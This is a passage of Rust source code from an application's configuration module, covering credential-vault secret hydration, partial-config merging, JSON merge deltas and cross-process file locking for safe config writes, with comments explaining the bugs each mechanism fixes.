        "vapid_private_key": take(obj, "vapid_private_key"),
        "vapid_public_key": take(obj, "vapid_public_key"),
        "vapid_subject": take(obj, "vapid_subject"),
    });

    obj.insert(
        "services".to_string(),
        serde_json::json!({
            "server": server,
            "auth": auth,
            "tls": { "mode": "off" },
            "relay": relay,
            "push": push,
        }),
    );
}

/// Read one secret from the credential vault.
///
/// `Ok(None)` means the vault answered and the secret genuinely is not there.
/// `Err` means the vault could not be consulted at all. Callers MUST keep those apart:
/// collapsing a failure into "absent" is how a valid secret gets deleted — see
/// [`hydrate_one_secret`].
fn read_secret(cred: crate::credentials::Credential<'_>) -> Result<Option<String>, String> {
    crate::credentials::get(cred)
}

/// What happened while hydrating one secret.
struct SecretHydration {
    /// The `*_exists` flag to record in the config.
    exists: bool,
    /// A plaintext secret was found in config.json and pushed into the vault, so the
    /// config must be rewritten to strip it from disk.
    migrated: bool,
}

/// Load one secret into `plaintext`, or migrate it into the vault if it is still
/// sitting in config.json.
///
/// `previous_exists` is what config.json last claimed. On a vault **read failure** it is
/// kept rather than reset to `false`, and that is the whole point of this function:
///
/// A transient keychain error used to be indistinguishable from "no secret". The flag
/// went to `false`, which made `preserve_redacted_app_config_secrets` skip the field
/// (it only preserves what it believes exists), so the next save reached
/// `persist_secret` with an empty value and `exists == false` — the one branch that
/// calls `credentials::delete`. A locked keychain for one second therefore destroyed a
/// working session token permanently. Keeping the flag makes that branch unreachable:
/// `persist_secret` returns early on `exists == true` without touching the vault.
fn hydrate_one_secret(
    cred: crate::credentials::Credential<'_>,
    plaintext: &mut String,
    previous_exists: bool,
    label: &str,
) -> SecretHydration {
    if !plaintext.is_empty() {
        // Plaintext left over from before the vault existed: move it in and tell the
        // caller to rewrite config.json, otherwise the cleartext copy lingers forever.
        match crate::credentials::set(cred, plaintext) {
            Ok(()) => {
                return SecretHydration {
                    exists: true,
                    migrated: true,
                };
            }
            Err(e) => {
                tracing::warn!(source = "config", "Failed to migrate {label} to vault: {e}");
                // Migration failed — the plaintext is all we have, so keep serving it and
                // do NOT rewrite the file, or the only copy would be erased.
                return SecretHydration {
                    exists: true,
                    migrated: false,
                };
            }
        }
    }

    match read_secret(cred) {
        Ok(Some(value)) => {
            *plaintext = value;
            SecretHydration {
                exists: true,
                migrated: false,
            }
        }
        Ok(None) => SecretHydration {
            // Development builds use a different vault from the released app.
            exists: cfg!(debug_assertions) && previous_exists,
            migrated: false,
        },
        Err(e) => {
            tracing::warn!(
                source = "config",
                "Could not read {label} from the credential vault: {e}. \
                 Keeping the recorded presence flag so the secret is not deleted."
            );
            SecretHydration {
                exists: previous_exists,
                migrated: false,
            }
        }
    }
}

/// Hydrate every vault-backed secret. Returns `true` when plaintext was migrated out of
/// config.json and the file must be rewritten.
#[must_use]
pub(crate) fn hydrate_app_config_secrets(config: &mut AppConfig) -> bool {
    let session = hydrate_one_secret(
        crate::credentials::Credential::RemoteSessionToken,
        &mut config.services.auth.session_token,
        config.services.auth.session_token_exists,
        "session token",
    );
    config.services.auth.session_token_exists = session.exists;

    let relay = hydrate_one_secret(
        crate::credentials::Credential::RelayToken,
        &mut config.services.relay.token,
        config.services.relay.token_exists.unwrap_or(false),
        "relay token",
    );
    config.services.relay.token_exists = Some(relay.exists);

    let push = hydrate_one_secret(
        crate::credentials::Credential::PushVapidPrivateKey,
        &mut config.services.push.vapid_private_key,
        config.services.push.vapid_private_key_exists,
        "VAPID private key",
    );
    config.services.push.vapid_private_key_exists = push.exists;

    session.migrated || relay.migrated || push.migrated
}

fn persist_secret(
    cred: crate::credentials::Credential<'_>,
    value: &str,
    exists: bool,
) -> Result<bool, String> {
    if !value.is_empty() {
        crate::credentials::set(cred, value)?;
        Ok(true)
    } else if exists {
        Ok(true)
    } else {
        crate::credentials::delete(cred)?;
        Ok(false)
    }
}

#[derive(Clone)]
struct AppSecretSnapshot {
    session_token: Option<String>,
    relay_token: Option<String>,
    vapid_private_key: Option<String>,
}

impl AppSecretSnapshot {
    fn capture() -> Result<Self, String> {
        Ok(Self {
            session_token: read_secret(crate::credentials::Credential::RemoteSessionToken)?,
            relay_token: read_secret(crate::credentials::Credential::RelayToken)?,
            vapid_private_key: read_secret(crate::credentials::Credential::PushVapidPrivateKey)?,
        })
    }

    fn restore(self) -> Result<(), String> {
        fn restore_one(
            cred: crate::credentials::Credential<'_>,
            value: Option<String>,
        ) -> Result<(), String> {
            match value {
                Some(value) => crate::credentials::set(cred, &value),
                None => crate::credentials::delete(cred),
            }
        }

        let mut errors = Vec::new();
        for (label, result) in [
            (
                "session token",
                restore_one(
                    crate::credentials::Credential::RemoteSessionToken,
                    self.session_token,
                ),
            ),
            (
                "relay token",
                restore_one(crate::credentials::Credential::RelayToken, self.relay_token),
            ),
            (
                "VAPID private key",
                restore_one(
                    crate::credentials::Credential::PushVapidPrivateKey,
                    self.vapid_private_key,
                ),
            ),
        ] {
            if let Err(error) = result {
                errors.push(format!("{label}: {error}"));
            }
        }
        if errors.is_empty() {
            Ok(())
        } else {
            Err(errors.join("; "))
        }
    }
}

fn config_for_disk(mut config: AppConfig) -> Result<AppConfig, String> {
    // All writes express current intent, including callers omitting this internal field.
    config.session_duration_migrated = true;
    config.scrollback_reflow_migrated = true;
    config.config_recovery = None;
    config.services.auth.session_token_exists = persist_secret(
        crate::credentials::Credential::RemoteSessionToken,
        &config.services.auth.session_token,
        config.services.auth.session_token_exists,
    )?;
    config.services.auth.session_token.clear();

    config.services.relay.token_exists = Some(persist_secret(
        crate::credentials::Credential::RelayToken,
        &config.services.relay.token,
        // `None` (never resolved by preserve_redacted_app_config_secrets) is
        // treated as "not known to exist" — matches the prior `bool` default.
        config.services.relay.token_exists.unwrap_or(false),
    )?);
    config.services.relay.token.clear();

    config.services.push.vapid_private_key_exists = persist_secret(
        crate::credentials::Credential::PushVapidPrivateKey,
        &config.services.push.vapid_private_key,
        config.services.push.vapid_private_key_exists,
    )?;
    config.services.push.vapid_private_key.clear();

    Ok(config)
}

pub(crate) fn preserve_redacted_app_config_secrets(config: &mut AppConfig, current: &AppConfig) {
    if config.services.auth.session_token.is_empty() && current.services.auth.session_token_exists {
        config.services.auth.session_token = current.services.auth.session_token.clone();
        config.services.auth.session_token_exists = true;
    }
    // DATA-1: `token_exists` is `Option<bool>` for relay specifically so we can tell
    // "caller omitted this field" (None — preserve) apart from "caller explicitly
    // cleared it" (Some(false) — honor the clear, matches ServicesTab.tsx's
    // `token_exists = v.length > 0` on the bearer-token input). A partial payload
    // (agent MCP `config/save`, partial PUT /config) that simply doesn't mention
    // relay.token_exists must NOT be treated the same as an explicit clear.
    if config.services.relay.token.is_empty()
        && config.services.relay.token_exists != Some(false)
        && current.services.relay.token_exists.unwrap_or(false)
    {
        config.services.relay.token = current.services.relay.token.clone();
        config.services.relay.token_exists = Some(true);
    }
    if config.services.push.vapid_private_key.is_empty()
        && current.services.push.vapid_private_key_exists
    {
        config.services.push.vapid_private_key = current.services.push.vapid_private_key.clone();
        config.services.push.vapid_private_key_exists = true;
    }
}

/// Deep-merge a possibly-partial config payload onto the current config.
///
/// `PUT /config` and the MCP `config` tool advertise "config fields to save",
/// but both used to deserialize the body straight into an `AppConfig`. Every
/// omitted field then fell back to its serde default — and `ServerConfig`
/// defaults `enabled` to `false`, so a partial save silently switched remote
/// access off on disk while the already-bound listener kept serving. The
/// divergence only surfaced at the next boot, as "it was listening when I quit
/// and dead when it came back". Merging onto the current snapshot keeps every
/// unmentioned field intact.
///
/// Objects merge key by key; arrays and scalars replace wholesale, so a caller
/// can still clear a list by sending an empty one or blank a string by sending
/// `""`.
#[cfg(test)]
pub(crate) fn merge_partial_app_config(
    current: &AppConfig,
    incoming: serde_json::Value,
) -> Result<AppConfig, String> {
    let mut merged =
        serde_json::to_value(current).map_err(|e| format!("Could not snapshot config: {e}"))?;
    merge_json_value(&mut merged, incoming);
    serde_json::from_value(merged).map_err(|e| format!("Invalid config: {e}"))
}

pub(crate) fn merge_json_value(base: &mut serde_json::Value, incoming: serde_json::Value) {
    match (base, incoming) {
        (serde_json::Value::Object(base_map), serde_json::Value::Object(incoming_map)) => {
            for (key, value) in incoming_map {
                merge_json_value(
                    base_map.entry(key).or_insert(serde_json::Value::Null),
                    value,
                );
            }
        }
        (base, incoming) => *base = incoming,
    }
}

/// Return the JSON merge delta that turns `base` into `desired`.
///
/// An omitted object key means "unchanged". A `null` value is an intentional
/// clear, including when a `skip_serializing_if = "Option::is_none"` field was
/// present in `base` and absent from `desired`. Arrays are values rather than
/// maps here, so a changed array replaces the previous array wholesale.
pub(crate) fn json_merge_delta(
    base: &serde_json::Value,
    desired: &serde_json::Value,
) -> Option<serde_json::Value> {
    match (base, desired) {
        (serde_json::Value::Object(base_map), serde_json::Value::Object(desired_map)) => {
            let mut delta = serde_json::Map::new();
            for (key, desired_value) in desired_map {
                match base_map.get(key) {
                    Some(base_value) => {
                        if let Some(value_delta) = json_merge_delta(base_value, desired_value) {
                            delta.insert(key.clone(), value_delta);
                        }
                    }
                    None => {
                        delta.insert(key.clone(), desired_value.clone());
                    }
                }
            }
            for key in base_map.keys() {
                if !desired_map.contains_key(key) {
                    delta.insert(key.clone(), serde_json::Value::Null);
                }
            }
            (!delta.is_empty()).then_some(serde_json::Value::Object(delta))
        }
        _ if base == desired => None,
        _ => Some(desired.clone()),
    }
}

fn apply_json_merge_delta(target: &mut serde_json::Value, delta: &serde_json::Value) {
    let serde_json::Value::Object(changes) = delta else {
        *target = delta.clone();
        return;
    };
    if !target.is_object() {
        *target = serde_json::Value::Object(serde_json::Map::new());
    }
    let object = target.as_object_mut().expect("object initialized above");
    for (key, change) in changes {
        if change.is_null() {
            object.remove(key);
        } else {
            apply_json_merge_delta(
                object.entry(key.clone()).or_insert(serde_json::Value::Null),
                change,
            );
        }
    }
}

pub(crate) fn apply_typed_json_merge_delta<T: Serialize + DeserializeOwned>(
    latest: &mut T,
    delta: &serde_json::Value,
) -> Result<(), String> {
    let mut merged = serde_json::to_value(&*latest).map_err(|e| e.to_string())?;
    apply_json_merge_delta(&mut merged, delta);
    *latest = serde_json::from_value(merged).map_err(|e| e.to_string())?;
    Ok(())
}

fn app_config_delta(base: &AppConfig, desired: &AppConfig) -> Result<serde_json::Value, String> {
    let base =
        serde_json::to_value(base).map_err(|e| format!("Could not serialize base config: {e}"))?;
    let desired = serde_json::to_value(desired)
        .map_err(|e| format!("Could not serialize requested config: {e}"))?;
    Ok(json_merge_delta(&base, &desired)
        .unwrap_or_else(|| serde_json::Value::Object(serde_json::Map::new())))
}

/// The remote-access settings whose change requires an HTTP server restart.
/// Shared by every config writer (IPC `save_config`, `PUT /config`, MCP
/// `config` save) so the transports cannot drift on when to rebind.
/// Auth username/password changes are live: middleware and login read the current
/// config per request, and the credential digest invalidates cached failures.
pub(crate) fn server_settings_changed(old: &AppConfig, new: &AppConfig) -> bool {
    old.services.server.enabled != new.services.server.enabled
        || old.services.server.port != new.services.server.port
        || old.services.server.ipv6_enabled != new.services.server.ipv6_enabled
}

/// Serializes every read-modify-write-persist of the app config.
///
/// The three writers (IPC `save_config`, `PUT /config`, MCP `config action=save`) plus
/// token rotation all did: read `state.config`, merge, write the file, store back. With
/// no lock, two overlapping saves both read the same snapshot and the second overwrote
/// the first — a classic lost update, and one of the two was often a security-relevant
/// field. `parking_lot` rather than `std`: a panic while holding this must not poison the
/// mutex and wedge every later config write.
static CONFIG_WRITE_LOCK: parking_lot::Mutex<()> = parking_lot::Mutex::new(());

/// Proof of holding `CONFIG_WRITE_LOCK`, required by `write_holding_lock` so its "caller
/// MUST already hold the lock" precondition is a compile error to violate, not just a
/// doc comment a future caller can miss.
struct ConfigWriteGuard(#[allow(dead_code)] parking_lot::MutexGuard<'static, ()>);

fn config_write_lock() -> ConfigWriteGuard {
    ConfigWriteGuard(CONFIG_WRITE_LOCK.lock())
}

/// Test-only: widens `load_app_config`'s read-to-write window so a concurrent writer
/// reliably lands inside it. Read from an env var rather than a `#[cfg(test)]` static
/// (the credentials.rs fault-injection pattern) because the two sides of the
/// `two_process_*` race tests below run in SEPARATE OS PROCESSES, which do not share
/// statics — only the environment carries across `std::process::Command::spawn`.
#[cfg(test)]
fn test_load_app_config_delay() {
    if let Ok(ms) = std::env::var("TUIC_TEST_LOAD_APP_CONFIG_DELAY_MS")
        && let Ok(ms) = ms.parse::<u64>()
    {
        std::thread::sleep(std::time::Duration::from_millis(ms));
    }
}

/// A cross-process-safe on-disk config file.
///
/// Two independent locks protect every write:
/// - `CONFIG_WRITE_LOCK` (in-process, `parking_lot::Mutex`) serializes writers within
///   this process, same as before this type existed.
/// - An advisory OS file lock (`std::fs::File::lock()`, stable since Rust 1.89; backed by
///   `flock(2)`/`LockFileEx`) serializes writers ACROSS
///   processes — the actual bug this type exists to fix: a debug and a release build
///   sharing one config directory each load a file, one saves, the other saves its now
///   stale whole-file copy on top, silently discarding the first write. A mutex alone
///   cannot fix this: it only serializes two writes that still clobber each other.
///
/// Lock order is always in-process THEN file lock, and the file lock is acquired at
/// most once per call — re-entering it from the same process would block against its
/// own earlier lock (advisory locks are tied to the open file description, not the
/// process/thread), not no-op like a reentrant mutex would. `write_holding_lock` exists
/// for explicit whole-document writes that already hold `CONFIG_WRITE_LOCK`.
pub(crate) struct ConfigFile<T> {
    path: PathBuf,
    /// Defaults to `<path>.lock`; set when the file lives in a directory the app must not litter.
    lock: Option<PathBuf>,
    _marker: std::marker::PhantomData<T>,
}

impl<T> ConfigFile<T>
where
    T: Serialize + DeserializeOwned + Default,
{
    pub(crate) fn new(filename: &str) -> Self {
        Self::at_path(config_dir().join(filename))
    }

    /// Construct for a file at an arbitrary path outside `config_dir()`.
    pub(crate) fn at_path(path: PathBuf) -> Self {
        Self {
            path,
            lock: None,
            _marker: std::marker::PhantomData,
        }
    }

    /// Like `at_path`, with the advisory lock kept at `lock` instead of beside the file.
    pub(crate) fn at_path_locked_at(path: PathBuf, lock: PathBuf) -> Self {
        Self {
            lock: Some(lock),
            ..Self::at_path(path)
        }
    }

    fn lock_path(&self) -> PathBuf {
        if let Some(lock) = &self.lock {
            return lock.clone();
        }
        let mut name = self.path.clone().into_os_string();
        name.push(".lock");
        PathBuf::from(name)
    }

    /// Open (creating if needed) and blockingly acquire the cross-process advisory
    /// lock. The returned handle releases the lock on drop.
    fn acquire_file_lock(&self) -> Result<std::fs::File, String> {
        if let Some(dir) = self.path.parent() {
            std::fs::create_dir_all(dir).map_err(|e| format!("Failed to create directory: {e}"))?;
        }
        if let Some(dir) = self.lock.as_deref().and_then(std::path::Path::parent) {
            std::fs::create_dir_all(dir).map_err(|e| format!("Failed to create directory: {e}"))?;
        }
        let file = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(false)
            .open(self.lock_path())
            .map_err(|e| format!("Failed to open config lock file: {e}"))?;
        file.lock()
            .map_err(|e| format!("Failed to acquire config file lock: {e}"))?;
        Ok(file)
    }

    /// No locking of its own — callers must already hold whichever locks apply.
    fn write_atomic(&self, value: &T) -> Result<(), String> {
        let json = serde_json::to_string_pretty(value).map_err(|e| e.to_string())?;
        persist_atomic(&self.path, json.as_bytes())
    }

    /// Read-modify-write under both locks. `mutate` receives a value freshly re-read
    /// from disk *inside* the file lock — any value the caller loaded earlier is
    /// discarded — so the closure always mutates the latest on-disk state, never a
    /// stale snapshot. Return `false` from `mutate` to skip the write entirely (for
    /// callers with an existing no-op path, e.g. removing a label that isn't set,
    /// which must not touch the file or its mtime).
    pub(crate) fn update<F>(&self, mutate: F) -> Result<(), String>
    where
        F: FnOnce(&mut T) -> bool,
    {
        self.update_with(|value| Ok(((), mutate(value))))
    }

    /// Read-modify-write under both locks and return a value derived from the exact
    /// pre/post state. A fallible mutation aborts before persistence; `changed = false`
    /// returns the result without touching the file.
    pub(crate) fn update_with<R, F>(&self, mutate: F) -> Result<R, String>
    where
        F: FnOnce(&mut T) -> Result<(R, bool), String>,
    {
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        let mut value = load_json_config_strict_from_path(&self.path)?;
        let (result, changed) = mutate(&mut value)?;
        if changed {
            self.write_atomic(&value)?;
        }
        Ok(result)
    }

    /// Strict variant for domains where treating corrupt input as `Default` would turn
    /// a recovery condition into data loss. Missing files still start from `Default`;
    /// unreadable or invalid files abort before the mutation runs.
    pub(crate) fn update_with_strict<R, F>(&self, mutate: F) -> Result<R, String>
    where
        F: FnOnce(&mut T) -> Result<(R, bool), String>,
    {
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        let mut value = load_json_config_strict_from_path(&self.path)?;
        let (result, changed) = mutate(&mut value)?;
        if changed {
            self.write_atomic(&value)?;
        }
        Ok(result)
    }

    /// Strict transaction for externally edited documents. An invalid read aborts
    /// without moving the file an editor may still have open for an in-place save.
    pub(crate) fn update_preserving_invalid<R, F>(&self, mutate: F) -> Result<R, String>
    where
        F: FnOnce(&mut T) -> Result<(R, bool), String>,
    {
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        let mut value = self.load_preserving_invalid()?;
        let (result, changed) = mutate(&mut value)?;
        if changed {
            self.write_atomic(&value)?;
        }
        Ok(result)
    }

    /// One-time rewrite of the raw document, under both locks, for keys the typed
    /// schema no longer accepts. When `mutate` changes it, the original bytes are
    /// first copied to `<file>.<backup_suffix>` (an existing copy is kept).
    pub(crate) fn rewrite_raw_with_backup<F>(
        &self,
        backup_suffix: &str,
        mutate: F,
    ) -> Result<bool, String>
    where
        F: FnOnce(&mut serde_json::Value) -> bool,
    {
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        let content = match std::fs::read_to_string(&self.path) {
            Ok(content) => content,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(false),
            Err(error) => return Err(format!("Could not read {}: {error}", self.path.display())),
        };
        let Ok(mut value) = serde_json::from_str::<serde_json::Value>(&content) else {
            return Ok(false);
        };
        if !mutate(&mut value) {
            return Ok(false);
        }
        let mut name = self.path.file_name().unwrap_or_default().to_os_string();
        name.push(".");
        name.push(backup_suffix);
        let backup = self.path.with_file_name(name);
        if !backup.exists() {
            persist_atomic(&backup, content.as_bytes())?;
        }
        let bytes = serde_json::to_vec_pretty(&value).map_err(|e| e.to_string())?;
        persist_atomic(&self.path, &bytes)?;
        Ok(true)
    }

    /// Read authoritative safety state without quarantining malformed input. Repeated
    /// ownership checks must not turn the first read error into an empty default.
    pub(crate) fn read_preserving_invalid(&self) -> Result<T, String> {
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        self.load_preserving_invalid()
    }

    /// Call only while holding both configuration locks.
    fn load_preserving_invalid(&self) -> Result<T, String> {
        match std::fs::read_to_string(&self.path) {
            Ok(content) => serde_json::from_str(&content)
                .map_err(|error| format!("Invalid {}: {error}", self.path.display())),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(T::default()),
            Err(error) => Err(format!("Could not read {}: {error}", self.path.display())),
        }
    }

    /// Apply only the fields changed by this caller to the latest locked file.
    /// Arrays are replaced as values; a null delta removes an object key.
    pub(crate) fn save_delta(&self, base: &T, desired: &T) -> Result<(), String> {
        self.save_delta_changed(base, desired).map(|_| ())
    }

    /// `save_delta` that reports whether the document on disk changed. An identical
    /// save returns `false` without rewriting the file.
    pub(crate) fn save_delta_changed(&self, base: &T, desired: &T) -> Result<bool, String> {
        let base = serde_json::to_value(base).map_err(|e| e.to_string())?;
        let desired = serde_json::to_value(desired).map_err(|e| e.to_string())?;
        let Some(delta) = json_merge_delta(&base, &desired) else {
            return Ok(false);
        };
        self.update_with(move |latest: &mut T| {
            let before = serde_json::to_value(&*latest).map_err(|e| e.to_string())?;
            apply_typed_json_merge_delta(latest, &delta)?;
            let changed = serde_json::to_value(&*latest).map_err(|e| e.to_string())? != before;
            Ok((changed, changed))
        })
    }

    /// Apply a caller delta to the domain-normalized latest document, under
    /// both locks. Derived defaults must not disappear when unchanged in a form.
    #[cfg(any(feature = "dictation", test))]
    pub(crate) fn save_delta_normalized(
        &self,
        base: &T,
        desired: &T,
        recover_invalid: bool,
        normalize: impl FnOnce(T) -> T,
    ) -> Result<(), String> {
        let base_json = serde_json::to_value(base).map_err(|e| e.to_string())?;
        let desired_json = serde_json::to_value(desired).map_err(|e| e.to_string())?;
        let delta = json_merge_delta(&base_json, &desired_json);
        let _guard = CONFIG_WRITE_LOCK.lock();
        let _file_lock = self.acquire_file_lock()?;
        let latest = match load_json_config_strict_from_path::<T>(&self.path) {
            Ok(latest) => latest,
            Err(_) if recover_invalid => return self.write_atomic(desired),
            Err(error) => return Err(error),
        };
        let before = serde_json::to_value(&latest).map_err(|e| e.to_string())?;
        let mut latest = normalize(latest);
        if let Some(delta) = delta {
            apply_typed_json_merge_delta(&mut latest, &delta)?;
        }
        if serde_json::to_value(&latest).map_err(|e| e.to_string())? != before {
            self.write_atomic(&latest)?;
        }
        Ok(())
    }

    /// Write `value` unconditionally, taking only the cross-process file lock — no
    /// stamp check. Takes only the file lock itself, not `CONFIG_WRITE_LOCK`: the
    /// `&ConfigWriteGuard` parameter proves the caller already holds it, which is what
    /// makes skipping it here safe. Re-acquiring it from inside this call would deadlock
    /// (`parking_lot::Mutex` is not reentrant). Callers use this only when complete
    /// document replacement is the intended operation.
    fn write_holding_lock(&self, _guard: &ConfigWriteGuard, value: &T) -> Result<(), String> {
        let _file_lock = self.acquire_file_lock()?;
        self.write_atomic(value)
    }

    /// Write `value` unconditionally under both locks — the "plain locked write" for
    /// callers replacing a whole document, as opposed to `update()`'s read-modify-write.
    #[cfg(test)]
    pub(crate) fn save(&self, value: &T) -> Result<(), String> {
        let guard = config_write_lock();
        self.write_holding_lock(&guard, value)
    }
}

/// Side effects the caller must action after a successful config write.
#[derive(Debug)]
pub(crate) struct ConfigSaveEffects {
    /// The settings opt-in, `mcp_capabilities` or `collapse_tools` moved — notify MCP clients.
    pub tools_changed: bool,
    /// A listener-affecting field moved — rebind the HTTP server.
    pub server_changed: bool,
}

/// Atomically apply a change to the app config.
///
/// `mutate` is handed this process's current cached config and returns the desired
/// value. Only the cached-to-desired delta is then applied to a fresh on-disk config
/// while the cross-process file lock is held. A second process may therefore have
/// changed unrelated fields since this process loaded its cache without those changes
/// being overwritten by a stale whole-document save. Redacted secrets are preserved,
/// the file is written, and `state.config` is refreshed from the merged value — all
/// inside the same critical section.
///
/// Synchronous on purpose: the body does blocking disk I/O, so async callers must reach
/// it through `spawn_blocking` rather than holding an async task across the write.
pub(crate) fn commit_config_change<F>(
    state: &crate::AppState,
    mutate: F,
) -> Result<ConfigSaveEffects, String>
where
    F: FnOnce(&AppConfig) -> Result<AppConfig, String>,
{
    let guard = config_write_lock();
    let cached = state.config.read().clone();
    let requested = mutate(&cached)?;
    commit_config_change_locked(state, &guard, cached.clone(), cached, requested, false)
}

/// Save an interactive client's edit relative to the snapshot it loaded.
pub(crate) fn commit_config_save(
    state: &crate::AppState,
    base: AppConfig,
    requested: AppConfig,
) -> Result<ConfigSaveEffects, String> {
    let guard = config_write_lock();
    let cached = state.config.read().clone();
    commit_config_change_locked(state, &guard, cached, base, requested, false)
}

/// Error text of a save refused because it changes an owner-confirmed setting.
pub(crate) const CONFIRMATION_REQUIRED: &str = "confirmation_required";

/// `commit_config_save` for a writer that bypasses the settings facade (`PUT /config`).
/// Refuses, before anything is written, any change to a setting the facade gates on
/// owner confirmation; those go through the facade's proposal/approval flow.
pub(crate) fn commit_config_save_unconfirmed(
    state: &crate::AppState,
    base: AppConfig,
    requested: AppConfig,
) -> Result<ConfigSaveEffects, String> {
    let guard = config_write_lock();
    let cached = state.config.read().clone();
    commit_config_change_locked(state, &guard, cached, base, requested, true)
}

fn commit_config_change_locked(
    state: &crate::AppState,
    _guard: &ConfigWriteGuard,
    cached: AppConfig,
    mut base: AppConfig,
    mut requested: AppConfig,
    refuse_owner_confirmed: bool,
) -> Result<ConfigSaveEffects, String> {
    preserve_redacted_app_config_secrets(&mut base, &cached);
    preserve_redacted_app_config_secrets(&mut requested, &cached);
    let delta = app_config_delta(&base, &requested)?;

    let file = ConfigFile::<AppConfig>::new(APP_CONFIG_FILE);
    let _file_lock = file.acquire_file_lock()?;
    let file_exists = file.path.exists();
    let (latest, _) = read_app_config_unlocked(&file.path)?;
    // A process may hold generated first-run values before config.json exists.
    // There is no competing persisted document in that case, so use the cache as
    // the base rather than dropping those values back to AppConfig::default().
    let mut latest = if file_exists { latest } else { cached.clone() };
    if cfg!(debug_assertions) {
        preserve_redacted_app_config_secrets(&mut latest, &cached);
    }
    let previous_json = serde_json::to_value(&latest)
        .map_err(|e| format!("Could not serialize current config: {e}"))?;
    let mut next_json = previous_json.clone();
    apply_json_merge_delta(&mut next_json, &delta);
    if refuse_owner_confirmed
        && crate::settings::policy::app_config_requires_confirmation(&previous_json, &next_json)
    {
        return Err(CONFIRMATION_REQUIRED.to_owned());
    }
    let settings_changed = next_json != previous_json;
    let mut next: AppConfig =
        serde_json::from_value(next_json).map_err(|e| format!("Invalid config: {e}"))?;
    migrate_settings_mcp_opt_in(&mut next, false);

    let effects = ConfigSaveEffects {
        tools_changed: cached.settings_mcp_enabled != next.settings_mcp_enabled
            || cached.mcp_capabilities != next.mcp_capabilities
            || cached.collapse_tools != next.collapse_tools,
        server_changed: server_settings_changed(&cached, &next),
    };

    // The file lock is already held from the authoritative read above. Acquiring it
    // again through save_app_config_locked would self-deadlock.
    save_app_config_with(next.clone(), |disk_config| file.write_atomic(disk_config))?;
    let reflow_changed = cached.scrollback_reflow != next.scrollback_reflow;
    let reflow = next.scrollback_reflow;
    let chat_selection_changed = cached.ai_chat_sessions != next.ai_chat_sessions
        || cached.ai_chat_workspace != next.ai_chat_workspace;
    *state.config.write() = next;
    crate::github_auth::sync_gh_cli_setting(state);
    if chat_selection_changed {
        crate::ai_chat_selection::publish(state);
    }
    // `new_vt_log_buffer` only reads the config when a grid is built, so live
    // sessions would keep the old behaviour until they are recreated.
    if reflow_changed {
        state.apply_reflow_history(reflow);
    }
    // Long-lived tasks that own a service's lifecycle watch this instead of
    // being restarted: see `relay_client::supervise`. It goes here, not in each
    // caller, because `ConfigSaveEffects` is only actioned by the callers that
    // remember to — and the relay toggle silently needing an app restart is
    // exactly what that costs.
    crate::relay_client::notify_config_changed(state);
    if settings_changed {
        crate::settings_changes::publish_change(state, "app", !effects.server_changed);
    }
    #[cfg(feature = "desktop")]
    if let Some(app) = state.app_handle.read().as_ref() {
        crate::background_mode::tray::desktop::schedule_sync(app);
    }
    Ok(effects)
}

/// Set `value` at a dotted `path` inside `doc`, requiring every segment to already
/// exist.
///
/// Missing keys are an error rather than being created: `AppConfig` does not
/// `deny_unknown_fields`, so a misspelled path would be dropped by serde on the way
/// back and the patch would report success while changing nothing. A created key and a
/// typo are indistinguishable here, so neither is allowed.
fn set_json_path(
    doc: &mut serde_json::Value,
    path: &str,
    value: serde_json::Value,
) -> Result<(), String> {
    if path.is_empty() {
        return Err("Config patch path must not be empty".to_string());
    }
    let mut segments: Vec<&str> = path.split('.').collect();
    if segments.iter().any(|segment| segment.is_empty()) {
        return Err(format!("Config patch path `{path}` has an empty segment"));
    }
    let leaf = segments
        .pop()
        .expect("split on a non-empty string yields at least one segment");

    let mut cursor = doc;
    for segment in segments {
        let map = cursor.as_object_mut().ok_or_else(|| {
            format!("Config patch path `{path}` descends into a non-object at `{segment}`")
        })?;
        cursor = map
            .get_mut(segment)
            .ok_or_else(|| format!("Unknown config patch path `{path}`: no field `{segment}`"))?;
    }

    let map = cursor.as_object_mut().ok_or_else(|| {
        format!("Config patch path `{path}` descends into a non-object at `{leaf}`")
    })?;
    if !map.contains_key(leaf) {
        return Err(format!(
            "Unknown config patch path `{path}`: no field `{leaf}`"
        ));
    }
    map.insert(leaf.to_string(), value);
    Ok(())
}

/// Apply a single value at a dotted `path` (`"font_size"`, `"services.server.port"`).
///
/// Deliberately delegates to `commit_config_change` instead of touching the file
/// itself: that keeps the patch on the SAME `CONFIG_WRITE_LOCK`, the SAME advisory file
/// lock and the SAME delta merge as every whole-object save. A second write path would
/// have to re-derive all three correctly, and the whole point of a per-key patch is to
/// narrow the delta, not to bypass the locking. Because the mutation touches exactly
/// one path, the delta `commit_config_change` computes IS that one key — so a
/// concurrent whole-object save in another process keeps its own fields.
///
/// DEFERRED (2026-09-06) — no transport exposes this yet, which is why it is
/// `#[allow(dead_code)]`: the only callers so far are its tests. Wiring it needs four
/// registrations, every one of them in a file held by another session at the time this
/// landed, so none could be added without clobbering peer work:
///
/// 1. `src-tauri/src/lib.rs` — a `#[tauri::command] config_patch` wrapper in the
///    `invoke_handler`. That wrapper MUST action the returned `ConfigSaveEffects`
///    exactly as `save_config` does (`state.mcp.tools_changed.send(())` on
///    `tools_changed`, `restart_server(...)` on `server_changed`); dropping them would
///    make patching `services.server.port` persist without rebinding the listener.
/// 2. `src-tauri/src/mcp_http/mod.rs` — the matching axum route (IPC/HTTP parity).
/// 3. `src/transport.ts` — the `COMMAND_TABLE` entry.
/// 4. `src/__tests__/transport.test.ts` — the mapping assertion.
///
/// Until 2-4 exist, a frontend caller would throw `No HTTP mapping for command` in
/// browser/PWA/remote mode (`transport.ts` `mapCommandToHttp`), so `settings.ts` is
/// deliberately NOT switched over to it — doing so would trade a working whole-object
/// save for a per-key path that is broken on every non-desktop transport.
#[allow(dead_code)]
pub(crate) fn apply_config_patch(
    state: &crate::AppState,
    path: &str,
    value: serde_json::Value,
) -> Result<ConfigSaveEffects, String> {
    commit_config_change(state, |current| {
        let mut doc = serde_json::to_value(current)
            .map_err(|e| format!("Could not serialize config: {e}"))?;
